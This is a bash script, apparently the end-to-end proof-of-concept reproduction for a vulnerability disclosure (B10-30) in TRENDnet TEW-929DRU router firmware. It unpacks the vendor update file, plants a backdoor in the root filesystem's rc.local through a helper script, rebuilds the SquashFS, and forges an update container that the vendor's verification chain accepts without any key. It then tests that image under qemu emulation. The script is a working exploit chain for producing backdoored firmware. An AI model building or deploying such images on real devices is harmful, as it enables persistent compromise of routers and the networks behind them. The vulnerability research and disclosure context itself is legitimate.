#!/bin/bash
# reproduce.sh <TEW-929DRU_v1.0.0.15.bin> [workdir]      (default workdir: ./_work/repro)
# End-to-end PoC for B10-30: unpack the vendor update file, plant a backdoor in the rootfs, rebuild it with
# stock tools, forge a container that the vendor update chain accepts, and run the vendor verification
# chain (um_handle_header, sysupgrade -T / platform_check_image, dumpimage -c) under qemu-aarch64.
set -euo pipefail
export PATH=$HOME/.local/go/bin:$HOME/.conda/envs/iotverify/bin:$PATH
FW=$(realpath "$1"); W=${2:-_work/repro}; P=$(cd "$(dirname "$0")" && pwd)
mkdir -p "$W/x/forge" "$W/logs"; W=$(cd "$W" && pwd); cd "$W"      # absolute paths from here on
echo "[1/6] unpack FIT / UBI / SquashFS"
python3 -I "$P/fit_tool.py" extract "$FW" x | tee logs/extract.txt
python3 -I "$P/fit_tool.py" inspect "$FW" > logs/fit_inspect.txt
(umask 000; unsquashfs -processors 4 -no-progress -d x/rootfs x/ubi/ubi_rootfs.img > logs/unsquashfs.txt 2>&1) || [ $? = 2 ]   # 2 = /dev/console not created (unprivileged)
echo "[2/6] plant the backdoor in /etc/rc.local"
python3 -I "$P/plant_backdoor.py" x/rootfs/etc/rc.local | tee logs/plant_backdoor.txt
echo "[3/6] rebuild the SquashFS with stock mksquashfs (xz + ARM BCJ filter = what the vendor kernel supports)"
printf '/dev/console c 600 0 0 5 1\n' > x/forge/pf.txt
mksquashfs x/rootfs x/forge/rootfs.sqfs -noappend -comp xz -b 262144 -Xbcj arm -no-xattrs -all-root -no-exports \
  -no-progress -processors 4 -pf x/forge/pf.txt > logs/mksquashfs.txt 2>&1
echo "[4/6] forge the update container (no key needed) + the stale-CRC control"
python3 -I "$P/forge_image.py" "$FW" x/forge/rootfs.sqfs x/forge/TEW-929DRU_v1.0.0.15_POC.bin \
  --stale-copy x/forge/TEW-929DRU_v1.0.0.15_POC_stale_crc.bin | tee logs/forge.txt
cp "$FW" x/forge/
echo "[5/6] build the qemu-aarch64 jail from the extracted rootfs"
bash "$P/emu/build_jail.sh" "$W/jail" "$W/x/rootfs" 013501 "$P/emu"
echo "[6/6] run the vendor verification chain on the three images"
bash "$P/emu/run_cases.sh" "$W" "$P/emu"
